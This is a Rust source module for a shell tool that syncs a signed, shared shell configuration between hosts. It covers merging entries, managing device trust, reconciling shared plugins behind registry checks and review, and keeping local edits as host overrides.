//! The shared shell config on a host, and exchanging it (#313).
//!
//! The model and the merge are `goatty_config::shared`. This module is the
//! part that runs on a host and between hosts:
//!
//! * **Storage.** Each host keeps `shared.json` (the signed document) and
//!   `shared-trust.json` (the devices it trusts on its own authority) next
//!   to `host.json`.
//! * **Requests** ([`api`]): goattyd answers them over the protocol's
//!   `Shared` message (v18); `goatty --local` calls
//!   [`HostService::shared_request`] in-process.
//! * **Applying.** When the document changes and this host follows the
//!   shared config, the host resolves its settings, reconciles the shared
//!   plugins (installs what its registries vouch for, uninstalls what the
//!   shared config removed, reports the rest as needing review), builds a
//!   generation and reloads idle shells ([`HostService::apply_shared`]). No
//!   GUI needs to be attached.
//! * **Relaying** ([`exchange`]). Daemons never talk to each other. A client
//!   connected to several of them pulls from each what it lacks and pushes
//!   to each what it lacks, so a change spreads through any client that
//!   connects to two hosts.
//! * **Edits on the host itself** (`goattyd settings set`, an older GUI's
//!   `SetHostSettings`) on a host that follows become that host's
//!   overrides, signed by the host's own key ([`HostService::capture`]):
//!   they apply there, and a trusted GUI can share them or keep them.

use std::collections::{BTreeMap, BTreeSet};
use std::path::PathBuf;

use anyhow::{Context, Result, bail};
use goatty_config::shared::{self, Entry, Hlc, Key, PluginPin, Roots, SharedDoc, Signer, Trust, VersionVector};
use goatty_config::{HostSettings, store};
use goatty_plugin::api as plugin_api;
use serde::{Deserialize, Serialize};

use crate::service::HostService;

/// Requests and replies, as JSON over the protocol's `Shared` message.
pub mod api {
    use goatty_config::shared::{Entry, VersionVector};
    use serde::{Deserialize, Serialize};

    #[derive(Debug, Clone, Serialize, Deserialize)]
    #[serde(tag = "op", rename_all = "snake_case")]
    pub enum Request {
        /// What this host has and decides ([`Status`]).
        Status,
        /// The entries newer than `have` (what the client lacks).
        Pull { have: VersionVector },
        /// Merge `entries`; when that changed something and this host
        /// follows the shared config, apply it before replying.
        Push { entries: Vec<Entry> },
        /// Trust `device` on this host (the connecting client's own device:
        /// whoever can connect to goattyd can already run commands here).
        Trust { device: String, name: String },
        /// Resolve and apply the shared config now.
        Apply,
    }

    #[derive(Debug, Clone, Serialize, Deserialize)]
    #[serde(tag = "kind", rename_all = "snake_case")]
    pub enum Reply {
        Status(Box<Status>),
        /// One page of what the client lacks (oldest first per device);
        /// `more`: pull again with the new version vector for the rest.
        Entries {
            entries: Vec<Entry>,
            have: VersionVector,
            #[serde(default)]
            more: bool,
        },
        Done,
    }

    /// How much entry JSON one `Pull` reply or `Push` request carries at
    /// most (a frame is at most 64 MiB).
    pub const PAGE_BYTES: usize = 16 << 20;

    /// A host's view of the shared config.
    #[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
    pub struct Status {
        /// This host's id (its device key).
        pub host: String,
        /// Its host name.
        pub name: String,
        /// What its document holds.
        pub have: VersionVector,
        pub entries: usize,
        /// Whether it follows the shared config (`None`: never decided).
        pub member: Option<bool>,
        /// Its trust roots, and every device it trusts.
        pub roots: Vec<String>,
        pub trusted: Vec<String>,
        /// Devices whose entries don't count here.
        pub untrusted: Vec<Untrusted>,
        /// Its own overrides only it signed (made there without a GUI).
        pub local_changes: Vec<String>,
        /// Shared plugins it couldn't install without another review.
        pub needs_review: Vec<Review>,
        /// Number of unresolved causal conflicts in the shared config (#382).
        #[serde(default)]
        pub conflicts: usize,
        /// The last time it applied the shared config.
        pub last_apply: Option<Applied>,
    }

    #[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
    pub struct Untrusted {
        pub device: String,
        pub name: Option<String>,
        pub entries: usize,
    }

    #[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
    pub struct Review {
        pub id: String,
        pub reason: String,
    }

    #[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
    pub struct Applied {
        pub unix: u64,
        pub ok: bool,
        /// What changed, or what went wrong.
        pub lines: Vec<String>,
        pub generation: Option<u32>,
        /// The shell configuration changed (shells were asked to reload).
        pub changed: bool,
    }
}

use api::{Applied, Review, Status, Untrusted};

/// The source of plugins installed from a directory.
const LOCAL_SOURCE: &str = "local";

/// This machine's device key as a [`Signer`].
pub struct Device {
    id: goatty_net::identity::Identity,
    pub name: String,
}

impl Signer for Device {
    fn device(&self) -> String {
        self.id.public()
    }

    fn sign(&self, msg: &[u8]) -> String {
        self.id.sign(msg)
    }
}

impl Device {
    /// The key in goatty's data dir (made on first use; the same key the
    /// tailnet uses).
    pub fn load(dirs: &crate::Dirs) -> Result<Device> {
        let paths = goatty_net::Paths::new(dirs.tailnet_dir());
        let id = goatty_net::identity::Identity::load_or_create(&paths.key())?;
        Ok(Device { id, name: hostname() })
    }
}

/// This computer's host name (empty when unknown).
pub fn hostname() -> String {
    #[cfg(unix)]
    {
        let mut buf = [0u8; 256];
        // SAFETY: `buf` is valid for writes of the length passed.
        let ok = unsafe { libc::gethostname(buf.as_mut_ptr().cast(), buf.len()) } == 0;
        if ok {
            let end = buf.iter().position(|&b| b == 0).unwrap_or(buf.len());
            let name = String::from_utf8_lossy(&buf[..end]).trim().to_owned();
            if !name.is_empty() {
                return name;
            }
        }
        std::fs::read_to_string("/etc/hostname").map(|s| s.trim().to_owned()).unwrap_or_default()
    }
    #[cfg(not(unix))]
    {
        std::env::var("COMPUTERNAME").unwrap_or_default()
    }
}

/// Where a host keeps the shared config: next to `host.json`.
#[derive(Debug, Clone)]
pub struct Files {
    pub doc: PathBuf,
    pub roots: PathBuf,
}

impl Files {
    pub fn next_to(host_file: &std::path::Path) -> Files {
        Files { doc: host_file.with_file_name("shared.json"), roots: host_file.with_file_name("shared-trust.json") }
    }
}

/// What a host's apply did, kept for [`Status::last_apply`].
#[derive(Debug, Default)]
pub struct State {
    pub last_apply: Option<Applied>,
    pub needs_review: Vec<Review>,
    /// The last apply didn't complete: the next push applies again even
    /// when it brings nothing new.
    pub retry: bool,
}

/// What reconciling the shared plugins did.
#[derive(Debug, Default)]
struct Reconciled {
    lines: Vec<String>,
    review: Vec<Review>,
    /// Something went wrong (not just "needs review").
    failed: bool,
    /// The shell configuration changed (shells should reload).
    reload: bool,
}

fn now_unix() -> u64 {
    std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0)
}

impl HostService {
    fn shared_files(&self) -> Result<Files> {
        let host_file = self.host_file.as_deref().context("no $HOME on this host: nowhere to keep the shared config")?;
        Ok(Files::next_to(host_file))
    }

    /// This host's device key.
    pub fn device(&self) -> Result<Device> {
        let dirs = self.launcher.dirs().context("no $HOME on this host")?;
        Device::load(dirs)
    }

    /// The personal plugins the shared config carries, each with whether
    /// it's for this host (OS, shell, goatty version): the ones that
    /// aren't are never written out here (`reconcile_personal`).
    pub(crate) fn shared_personal(&self) -> BTreeMap<String, bool> {
        let Ok((doc, _, trust)) = self.shared_doc() else { return BTreeMap::new() };
        let target = goatty_plugin::current_target();
        doc.personal(&trust)
            .into_iter()
            .map(|(id, (value, _))| {
                let here = serde_json::from_value::<goatty_plugin::personal::Bundle>(value)
                    .ok()
                    .and_then(|b| b.manifest().ok())
                    .is_none_or(|m| m.compatible(goatty_plugin::GOATTY_VERSION, &target).is_ok());
                (id, here)
            })
            .collect()
    }

    /// The document, the trust roots and what they make trusted.
    pub fn shared_doc(&self) -> Result<(SharedDoc, Roots, Trust)> {
        let files = self.shared_files()?;
        let doc = SharedDoc::load(&files.doc);
        let roots = Roots::load(&files.roots);
        let trust = doc.trust(&roots.devices());
        Ok((doc, roots, trust))
    }

    /// Answer a shared-config request (the protocol's `Shared` message).
    /// A push that changes something is applied before the reply: call off
    /// the UI thread.
    pub fn shared_request(&self, req: api::Request) -> Result<api::Reply> {
        match req {
            api::Request::Status => Ok(api::Reply::Status(Box::new(self.shared_status()?))),
            api::Request::Pull { have } => {
                let (doc, ..) = self.shared_doc()?;
                let (entries, more) = doc.newer_than_page(&have, api::PAGE_BYTES);
                Ok(api::Reply::Entries { entries, have: doc.version(), more })
            }
            api::Request::Push { entries } => {
                let retry = self.shared_state.lock().unwrap_or_else(|e| e.into_inner()).retry;
                if self.merge_shared(entries)? > 0 || retry {
                    self.apply_shared();
                }
                Ok(api::Reply::Status(Box::new(self.shared_status()?)))
            }
            api::Request::Trust { device, name } => {
                if !shared::is_device_id(&device) {
                    bail!("not a device key: {device:?}");
                }
                let files = self.shared_files()?;
                let _guard = self.shared_lock()?;
                let mut roots = Roots::load(&files.roots);
                if roots.add(&device, &name) {
                    roots.save(&files.roots).with_context(|| format!("save {}", files.roots.display()))?;
                    log::info!("shared config: trusting {} ({})", shared::short_id(&device), name);
                    drop(_guard);
                    // Its entries may count now.
                    self.apply_shared();
                }
                Ok(api::Reply::Done)
            }
            api::Request::Apply => {
                self.apply_shared();
                Ok(api::Reply::Status(Box::new(self.shared_status()?)))
            }
        }
    }

    /// Merge entries into `shared.json`. Returns how many changed it.
    pub fn merge_shared(&self, entries: Vec<Entry>) -> Result<usize> {
        if entries.is_empty() {
            return Ok(0);
        }
        let files = self.shared_files()?;
        let _guard = self.shared_lock()?;
        let mut doc = SharedDoc::load(&files.doc);
        let trust = doc.trust(&Roots::load(&files.roots).devices());
        let own = self.device().ok().map(|d| d.device());
        let n = doc.merge_trusted(entries, &trust, own.as_deref());
        if n > 0 {
            doc.save(&files.doc).with_context(|| format!("save {}", files.doc.display()))?;
        }
        Ok(n)
    }

    pub fn shared_status(&self) -> Result<Status> {
        let (doc, roots, trust) = self.shared_doc()?;
        let host = self.device()?.device();
        let untrusted = doc
            .untrusted(&trust)
            .into_iter()
            .map(|(device, entries)| Untrusted { name: doc.name(&device, &trust), device, entries })
            .collect();
        let state = self.shared_state.lock().unwrap_or_else(|e| e.into_inner());
        let conflicts = doc.conflicts(&trust).len();
        Ok(Status {
            member: doc.member(&host, &trust),
            local_changes: doc.local_changes(&host, &trust),
            name: hostname(),
            host,
            have: doc.version(),
            entries: doc.len(),
            roots: roots.devices().into_iter().collect(),
            trusted: trust.devices.into_iter().collect(),
            untrusted,
            needs_review: state.needs_review.clone(),
            conflicts,
            last_apply: state.last_apply.clone(),
        })
    }

    /// Apply the shared config if this host follows it: plugins first (an
    /// install switches its plugin on), then the settings as one generation,
    /// then a reload of idle shells. The outcome goes to
    /// [`Status::last_apply`]; nothing here fails the request that caused it.
    ///
    /// The whole apply holds the shared-files lock (also against goattyd's
    /// CLI in another process), so an older document can't be committed
    /// after a newer one.
    pub fn apply_shared(&self) -> Option<Applied> {
        let _guard = self.shared_apply.lock().unwrap_or_else(|e| e.into_inner());
        let outcome = match self.shared_lock().and_then(|_files| self.apply_shared_inner()) {
            Ok(None) => return None,
            Ok(Some(a)) => a,
            Err(e) => {
                log::warn!("couldn't apply the shared config: {e:#}");
                Applied { unix: now_unix(), ok: false, lines: vec![format!("{e:#}")], generation: self.active_generation(), changed: false }
            }
        };
        let mut state = self.shared_state.lock().unwrap_or_else(|e| e.into_inner());
        state.retry = !outcome.ok;
        state.last_apply = Some(outcome.clone());
        Some(outcome)
    }

    fn apply_shared_inner(&self) -> Result<Option<Applied>> {
        let (doc, _, trust) = self.shared_doc()?;
        let host = self.device()?.device();
        if doc.member(&host, &trust) != Some(true) {
            return Ok(None);
        }
        let conflicts = doc.conflicts(&trust);
        let conflict_keys: BTreeSet<String> = conflicts.iter().map(|c| c.key.clone()).collect();
        let host_overrides = doc.overrides(&host, &trust);
        let mut conflicted_settings = BTreeSet::new();
        let mut conflicted_plugins = BTreeSet::new();
        let mut conflicted_personal = BTreeSet::new();
        for c in &conflicts {
            match Key::parse(&c.key) {
                Some(Key::Setting(p)) if !host_overrides.contains_key(&p) => {
                    conflicted_settings.insert(p);
                }
                Some(Key::Override { host: h, path }) if h == host => {
                    conflicted_settings.insert(path);
                }
                Some(Key::Plugin(id)) => {
                    conflicted_plugins.insert(id);
                }
                Some(Key::Personal(id)) => {
                    conflicted_personal.insert(id);
                }
                _ => {}
            }
        }
        let mut r = self.reconcile_plugins(&doc, &trust, &conflicted_plugins);
        let personal = self.reconcile_personal(&doc, &trust, &conflicted_personal);
        r.lines.extend(personal.lines);
        r.review.extend(personal.review);
        r.failed |= personal.failed;
        r.reload |= personal.reload;
        let mut lines = r.lines;
        self.shared_state.lock().unwrap_or_else(|e| e.into_inner()).needs_review = r.review;

        let applied_path = self.launcher.dirs().map(crate::Dirs::shared_applied);
        let prev_applied = applied_path.as_deref().and_then(load_applied_state);
        let (overridden, next_applied) = find_overridden(&doc, &trust, &host, prev_applied.as_ref(), &conflict_keys);

        let current = self.settings().file;
        let mut resolved = doc.resolve_preserving(Some(&host), &trust, &current.value, &conflicted_settings).value;
        keep_host_only_plugins(&doc, &trust, &host, &current.value, &mut resolved);
        // An install or uninstall may have built a generation already.
        let mut changed = r.reload;
        let mut ok = !r.failed;
        if resolved != current.value {
            let before = current.value.clone();
            match self.set(&store::to_json(&resolved, &current.unknown), true) {
                Ok(o) if o.applied => {
                    changed |= !o.diff.is_empty();
                    let n = shared::changes(&before, &resolved).len();
                    lines.push(format!("applied {n} setting change(s) from the shared config"));
                    // What this host can't use of an applied config (zsh aliases under
                    // PowerShell, settings of a plugin it doesn't have) is a known
                    // limitation its own settings pages show, not a failed apply.
                    for i in &o.issues {
                        log::info!("shared config: {i}");
                    }
                }
                Ok(o) => {
                    ok = false;
                    lines.push("the shared settings weren't applied".into());
                    lines.extend(o.issues);
                }
                Err(e) => {
                    ok = false;
                    lines.push(format!("the shared settings don't build here: {e:#}"));
                }
            }
        }
        if ok {
            if !overridden.is_empty() {
                if self.active_generation().is_none()
                    && let Err(e) = self.launcher.apply(&self.settings())
                {
                    log::warn!("couldn't build a generation to record overridden shared values: {e:#}");
                }
                if let (Some(dirs), Some(gen_num)) = (self.launcher.dirs(), self.active_generation()) {
                    match crate::history::record_overridden(dirs, gen_num, &overridden) {
                        Ok(()) => {
                            lines.push(format!("kept {} overridden value(s) from other devices in generation {gen_num}", overridden.len()));
                        }
                        Err(e) => log::warn!("couldn't record overridden shared values in generation {gen_num}: {e:#}"),
                    }
                }
            }
            if let Some(path) = &applied_path
                && let Err(e) = save_applied_state(path, &next_applied)
            {
                log::warn!("couldn't save {}: {e:#}", path.display());
            }
        }
        if changed && let Err(e) = self.reload_shells() {
            log::info!("couldn't reload shells after the shared config changed: {e:#}");
        }
        for l in &lines {
            log::info!("shared config: {l}");
        }
        Ok(Some(Applied { unix: now_unix(), ok, lines, generation: self.active_generation(), changed }))
    }

    /// Install or update the shared plugins this host's registries vouch
    /// for, and uninstall the ones the shared config removed. Returns what
    /// happened and what needs a review on this host. Plugins with an
    /// unresolved causal conflict are left untouched until resolved.
    fn reconcile_plugins(&self, doc: &SharedDoc, trust: &Trust, conflicted: &BTreeSet<String>) -> Reconciled {
        let mut out = Reconciled::default();
        let mut pins = doc.plugins(trust);
        let mut removed = doc.removed_plugins(trust);
        if !conflicted.is_empty() {
            pins.retain(|id, _| !conflicted.contains(id));
            removed.retain(|id| !conflicted.contains(id));
        }
        if pins.is_empty() && removed.is_empty() {
            return out;
        }
        let catalog = match self.plugin_request(plugin_api::Request::Catalog { refresh: false }) {
            Ok(plugin_api::Reply::Catalog(c)) => c,
            Ok(other) => {
                out.failed = true;
                out.lines.push(format!("unexpected plugin reply {other:?}"));
                return out;
            }
            Err(e) => {
                out.failed = true;
                out.lines.push(format!("couldn't read the plugins here: {e:#}"));
                return out;
            }
        };
        let installed: BTreeMap<&str, &plugin_api::Installed> =
            catalog.installed.iter().filter(|i| !i.builtin).map(|i| (i.id.as_str(), i)).collect();
        for (id, pin) in &pins {
            if let Some(i) = installed.get(id.as_str()) {
                if i.source != pin.registry {
                    // Not the plugin the shared config means: don't replace it unasked.
                    let reason = format!("installed here from {}; the shared config has it from {}", i.source, pin.registry);
                    out.review.push(Review { id: id.clone(), reason });
                    continue;
                }
                if i.version == pin.version || crate::plugins::newer(&i.version, &pin.version) {
                    continue;
                }
            }
            if let Err(reason) = registry_vouches(&catalog, pin) {
                out.review.push(Review { id: id.clone(), reason });
                continue;
            }
            // A plugin for another OS or shell (a Linux-only tool shared from
            // a Linux host to a Windows one): nothing to install or review here.
            if let Some(why) = not_for_this_host(&catalog, id, pin).map(str::to_owned).or_else(|| self.pin_incompatible(id, pin)) {
                log::info!("shared config: {id} {} isn't for this host ({why}); skipped", pin.version);
                continue;
            }
            match self.install_pinned(id, pin) {
                Ok(c) => {
                    out.reload |= c.reload;
                    out.lines.push(c.lines.first().cloned().unwrap_or_else(|| format!("installed {id} {}", pin.version)));
                }
                // Not the plugin that was approved: a person has to look.
                Err(Install::Review(reason)) => out.review.push(Review { id: id.clone(), reason }),
                // A download or the host's plugin store failed: the next exchange tries again.
                Err(Install::Failed(e)) => {
                    out.failed = true;
                    out.lines.push(format!("couldn't install {id} {}: {e:#}", pin.version));
                }
            }
        }
        for id in removed {
            let Some(i) = installed.get(id.as_str()) else { continue };
            if i.source == LOCAL_SOURCE {
                continue;
            }
            match self.uninstall_plugin(&id) {
                Ok(c) => {
                    out.reload |= c.reload;
                    out.lines.push(format!("uninstalled {id} (removed from the shared config)"));
                }
                Err(e) => {
                    out.failed = true;
                    out.lines.push(format!("couldn't uninstall {id}: {e:#}"));
                }
            }
        }
        out
    }

    /// Install or update the personal plugins of the shared config (#564)
    /// whose exact files someone approved on this host, write out the rest
    /// for a review (`needs_review`), and uninstall the ones the shared
    /// config removed. A plugin installed here from a folder or a registry
    /// is never replaced: the shared copy of one by the same name waits for
    /// a person.
    fn reconcile_personal(&self, doc: &SharedDoc, trust: &Trust, conflicted: &BTreeSet<String>) -> Reconciled {
        use crate::plugins::personal;
        use goatty_plugin::personal::Bundle;
        let mut out = Reconciled::default();
        let Some(dirs) = self.launcher.dirs().cloned() else { return out };
        let mut bundles = doc.personal(trust);
        let mut removed = doc.removed_personal(trust);
        bundles.retain(|id, _| !conflicted.contains(id));
        removed.retain(|id| !conflicted.contains(id));
        // Conflicted ones keep their written-out copy until resolved.
        let keep: BTreeSet<String> = bundles.keys().chain(conflicted).cloned().collect();
        if bundles.is_empty() && removed.is_empty() {
            personal::prune(&dirs, &keep);
            return out;
        }
        let lock = match crate::plugins::lock::Lock::load(&dirs) {
            Ok(l) => l,
            Err(e) => {
                out.failed = true;
                out.lines.push(format!("couldn't read the plugins here: {e:#}"));
                return out;
            }
        };
        let target = goatty_plugin::current_target();
        for (id, (value, signer)) in &bundles {
            let from = doc.name(signer, trust).unwrap_or_else(|| shared::short_id(signer).to_owned());
            let mut review = |reason: String| out.review.push(Review { id: id.clone(), reason });
            let bundle = match serde_json::from_value::<Bundle>(value.clone()) {
                Ok(b) if b.id == *id => b,
                Ok(b) => {
                    review(format!("the shared config's copy (from {from}) holds plugin {:?}", b.id));
                    continue;
                }
                Err(e) => {
                    review(format!("the shared config's copy (from {from}) isn't a plugin: {e}"));
                    continue;
                }
            };
            let m = match bundle.manifest() {
                Ok(m) => m,
                Err(e) => {
                    review(format!("the shared config's copy (from {from}) isn't a valid plugin: {e:#}"));
                    continue;
                }
            };
            if crate::builtins::get(id).is_some() {
                log::info!("shared config: personal plugin {id} has the name of one that comes with goatty; skipped");
                continue;
            }
            match lock.plugins.get(id) {
                // Written on this host: its own folder is what counts here.
                Some(e) if e.source == LOCAL_SOURCE => continue,
                Some(e) if e.source != plugin_api::SHARED_SOURCE => {
                    review(format!("installed here from {}; the shared config has a personal plugin by that name (from {from})", e.source));
                    continue;
                }
                Some(e) if personal::installed_digest(&e.files) == bundle.digest() => continue,
                _ => {}
            }
            // A plugin for another OS or shell: nothing to install or review here.
            if let Err(why) = m.compatible(goatty_plugin::GOATTY_VERSION, &target) {
                log::info!("shared config: personal plugin {id} {} isn't for this host ({why}); skipped", m.version);
                continue;
            }
            if let Err(e) = personal::stage(&dirs, &bundle) {
                out.failed = true;
                out.lines.push(format!("couldn't write out personal plugin {id}: {e:#}"));
                continue;
            }
            let plan = match self.plugin_request(plugin_api::Request::Plan { id: id.clone(), version: Some(m.version.clone()) }) {
                Ok(plugin_api::Reply::Plan(p)) if p.source == plugin_api::SHARED_SOURCE => *p,
                Ok(_) => {
                    review(format!("{} {} from {from} didn't plan as the shared copy", m.name, m.version));
                    continue;
                }
                Err(e) => {
                    review(format!("{} {} from {from} can't be installed here: {e:#}", m.name, m.version));
                    continue;
                }
            };
            if !personal::approved(&dirs, &bundle.digest()) {
                review(personal_review(&plan, &from));
                continue;
            }
            match self.plugin_request(plugin_api::Request::Install { id: id.clone(), version: Some(plan.version), approved: plan.digest }) {
                Ok(plugin_api::Reply::Changed(c)) => {
                    out.reload |= c.reload;
                    out.lines.push(c.lines.first().cloned().unwrap_or_else(|| format!("installed {id} {}", m.version)));
                }
                Ok(other) => {
                    out.failed = true;
                    out.lines.push(format!("unexpected plugin reply {other:?}"));
                }
                Err(e) => {
                    out.failed = true;
                    out.lines.push(format!("couldn't install {id} {}: {e:#}", m.version));
                }
            }
        }
        for id in removed {
            if lock.plugins.get(&id).is_none_or(|e| e.source != plugin_api::SHARED_SOURCE) {
                continue;
            }
            match self.uninstall_plugin(&id) {
                Ok(c) => {
                    out.reload |= c.reload;
                    out.lines.push(format!("uninstalled {id} (removed from the shared config)"));
                }
                Err(e) => {
                    out.failed = true;
                    out.lines.push(format!("couldn't uninstall {id}: {e:#}"));
                }
            }
        }
        personal::prune(&dirs, &keep);
        out
    }

    /// Why the pinned version can't be installed here, by its manifest in
    /// this host's registry snapshots (for indexes that don't say).
    fn pin_incompatible(&self, id: &str, pin: &PluginPin) -> Option<String> {
        self.plugins(|p| Ok(p.incompatible(id, &pin.version))).ok().flatten()
    }

    /// Install `id` at the pinned version, if this host's plan is exactly
    /// that plugin (same signed registry and version, nothing else needed).
    fn install_pinned(&self, id: &str, pin: &PluginPin) -> Result<plugin_api::Changed, Install> {
        let plan = |refresh: bool| -> Result<plugin_api::Plan> {
            if refresh {
                self.plugin_request(plugin_api::Request::Catalog { refresh: true })?;
            }
            match self.plugin_request(plugin_api::Request::Plan { id: id.to_owned(), version: Some(pin.version.clone()) })? {
                plugin_api::Reply::Plan(p) => Ok(*p),
                other => bail!("unexpected plugin reply {other:?}"),
            }
        };
        let plan = plan(false).or_else(|_| plan(true)).map_err(Install::Failed)?;
        let step = crate::sync::PluginStep {
            id: id.to_owned(),
            name: plan.name.clone(),
            version: pin.version.clone(),
            registry: pin.registry.clone(),
            replaces: None,
        };
        crate::sync::check_plan(&step, &plan).map_err(|e| Install::Review(format!("{e:#}")))?;
        match self.plugin_request(plugin_api::Request::Install { id: plan.id, version: Some(plan.version), approved: plan.digest }) {
            Ok(plugin_api::Reply::Changed(c)) => Ok(c),
            Ok(other) => Err(Install::Failed(anyhow::anyhow!("unexpected plugin reply {other:?}"))),
            Err(e) => Err(Install::Failed(e)),
        }
    }

    /// Turn a direct edit of a following host's settings (`before` → the
    /// settings now stored) into overrides signed by this host, so the next
    /// apply keeps them. Machine-only values aren't touched. Does nothing
    /// on a host that doesn't follow the shared config.
    ///
    /// `after` is what the edit committed (not a later read, which could
    /// include a shared apply that ran in between).
    pub fn capture(&self, before: &HostSettings, after: &HostSettings) -> Result<usize> {
        let (doc, _, trust) = self.shared_doc()?;
        let device = self.device()?;
        let host = device.device();
        if doc.member(&host, &trust) != Some(true) {
            return Ok(0);
        }
        let existing = doc.overrides(&host, &trust);
        let entries: Vec<Entry> = shared::override_entries(&doc, &trust, &host, before, after, doc.next_hlc(), &device)
            .into_iter()
            // Removing an override that isn't there changes nothing.
            .filter(|e| !e.deleted || matches!(e.parsed_key(), Some(Key::Override { path, .. }) if existing.contains_key(&path)))
            .collect();
        let n = self.merge_shared(entries)?;
        if n > 0 {
            log::info!("shared config: kept {n} change(s) made on this host as its overrides");
        }
        Ok(n)
    }

    /// [`set`](Self::set), keeping the change on a host that follows the
    /// shared config (as its overrides, [`capture`](Self::capture)).
    ///
    /// When the edit is saved but can't be kept in the shared config, the
    /// outcome says so (the next shared update may undo it).
    pub fn set_captured(&self, json: &str, apply: bool) -> Result<crate::service::ApplyOutcome> {
        let before = self.settings().file.value;
        let mut outcome = self.set(json, apply)?;
        if apply
            && outcome.applied
            && let Err(e) = self.capture(&before, &store::parse::<HostSettings>(json).value)
        {
            log::warn!("couldn't keep the change in the shared config: {e:#}");
            outcome.issues.push(format!(
                "saved on this host, but couldn't keep it as this host's override in the shared config ({e:#}); the next shared update may undo it"
            ));
        }
        Ok(outcome)
    }

    /// Sign entries as this host and merge them (`goattyd settings set
    /// --shared`), then apply.
    pub fn publish(&self, make: impl FnOnce(&SharedDoc, &Trust, Hlc, &Device) -> Vec<Entry>) -> Result<usize> {
        let (doc, _, trust) = self.shared_doc()?;
        let device = self.device()?;
        let entries = make(&doc, &trust, doc.next_hlc(), &device);
        let n = self.merge_shared(entries)?;
        if n > 0 {
            self.apply_shared();
        }
        Ok(n)
    }

    /// One change to the shared files at a time: in this process, and
    /// against goattyd's CLI in another (`shared.lock`).
    fn shared_lock(&self) -> Result<SharedGuard<'_>> {
        let mutex = self.shared_files_lock.lock().unwrap_or_else(|e| e.into_inner());
        let path = self.shared_files()?.doc.with_file_name("shared.lock");
        if let Some(dir) = path.parent() {
            std::fs::create_dir_all(dir).with_context(|| format!("create {}", dir.display()))?;
        }
        let file = std::fs::OpenOptions::new()
            .create(true)
            .truncate(false)
            .write(true)
            .open(&path)
            .with_context(|| format!("open {}", path.display()))?;
        file.lock().with_context(|| format!("lock {}", path.display()))?;
        Ok(SharedGuard { _mutex: mutex, _file: file })
    }
}

/// Why a shared plugin wasn't installed.
enum Install {
    /// The host offers something else than what was approved.
    Review(String),
    /// Something went wrong on the way (worth another try).
    Failed(anyhow::Error),
}

/// Held while changing the shared files (the file lock goes with the file).
struct SharedGuard<'a> {
    _mutex: std::sync::MutexGuard<'a, ()>,
    _file: std::fs::File,
}

/// Bookkeeping of what this host last applied from the shared config, so
/// values from other devices that lost a concurrent edit can be recorded
/// once in the generation history (#323). Local to this host; never synced.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
struct AppliedState {
    /// Newest accepted clock per device as of the last apply.
    #[serde(default)]
    seen: VersionVector,
    /// Winning `(hlc, device)` per deciding key (`set/…`, `host/<this>/…`, `plugin/…`).
    #[serde(default)]
    winners: BTreeMap<String, (Hlc, String)>,
}

fn load_applied_state(path: &std::path::Path) -> Option<AppliedState> {
    std::fs::read_to_string(path).ok().and_then(|s| serde_json::from_str(&s).ok())
}

fn save_applied_state(path: &std::path::Path, state: &AppliedState) -> Result<()> {
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir)?;
    }
    let mut text = serde_json::to_string_pretty(state)?;
    text.push('\n');
    store::write_text(path, &text).map(drop).with_context(|| format!("write {}", path.display()))
}

/// Find shared-config values from other devices that lost to the winning
/// entry for this apply (#323), together with the new [`AppliedState`] to
/// record once the apply succeeds.
///
/// On a host's very first apply (`prev` is `None`, e.g. a new machine
/// joining an existing setup), no historical losers are emitted so months
/// of old edits aren't dumped into its first generation.
fn find_overridden(
    doc: &SharedDoc,
    trust: &Trust,
    host: &str,
    prev: Option<&AppliedState>,
    conflict_keys: &BTreeSet<String>,
) -> (Vec<crate::history::Overridden>, AppliedState) {
    let mut seen = VersionVector::new();
    let mut all_keys = BTreeSet::new();
    for e in doc.entries() {
        all_keys.insert(e.key.as_str());
        if trust.accepts(e) {
            let t = seen.entry(e.device.clone()).or_default();
            *t = (*t).max(e.hlc);
        }
    }

    let mut overridden_paths = BTreeSet::new();
    let mut deciding: Vec<(String, &Entry)> = Vec::new();
    for &key in &all_keys {
        if let Some(Key::Override { host: h, path }) = Key::parse(key)
            && h == host
            && HostSettings::scope(&path) == shared::Scope::Shared
            && let Some(w) = doc.winner(key, trust)
        {
            if !w.deleted {
                overridden_paths.insert(path);
            }
            deciding.push((key.to_owned(), w));
        }
    }
    for &key in &all_keys {
        match Key::parse(key) {
            Some(Key::Setting(path)) if HostSettings::scope(&path) == shared::Scope::Shared && !overridden_paths.contains(&path) => {
                if let Some(w) = doc.winner(key, trust) {
                    deciding.push((key.to_owned(), w));
                }
            }
            Some(Key::Plugin(_) | Key::Personal(_)) => {
                if let Some(w) = doc.winner(key, trust) {
                    deciding.push((key.to_owned(), w));
                }
            }
            _ => {}
        }
    }
    deciding.sort_by(|(a, _), (b, _)| a.cmp(b));

    let winners: BTreeMap<String, (Hlc, String)> = deciding.iter().map(|(k, w)| (k.clone(), (w.hlc, w.device.clone()))).collect();
    let next = AppliedState { seen, winners };

    let Some(prev) = prev else {
        return (Vec::new(), next);
    };

    let mut out = Vec::new();
    for (key, winner) in deciding {
        if conflict_keys.contains(&key) {
            continue;
        }
        let mut losers: Vec<&Entry> = doc
            .all_for(&key)
            .filter(|e| trust.accepts(e) && e.device != winner.device && e.value() != winner.value())
            .filter(|e| {
                let newly_accepted = prev.seen.get(&e.device).is_none_or(|t| e.hlc > *t);
                let replaced_prev_winner =
                    winner.device != host && prev.winners.get(&key).is_some_and(|(hlc, dev)| *hlc == e.hlc && dev == &e.device);
                newly_accepted || replaced_prev_winner
            })
            .collect();
        losers.sort_by(|a, b| (b.hlc, &b.device).cmp(&(a.hlc, &a.device)));
        for e in losers {
            out.push(crate::history::Overridden {
                key: key.clone(),
                value: e.value().cloned(),
                device: e.device.clone(),
                device_name: doc.name(&e.device, trust),
                hlc: e.hlc,
            });
        }
    }
    (out, next)
}

/// Why the pinned plugin can't be installed on this host (another OS or
/// shell, no build for it, a newer goatty), as its registry says.
fn not_for_this_host<'c>(catalog: &'c plugin_api::Catalog, id: &str, pin: &PluginPin) -> Option<&'c str> {
    catalog
        .available
        .iter()
        .find(|a| a.id == id && a.registry == pin.registry && a.version == pin.version)
        .and_then(|a| a.incompatible.as_deref())
}

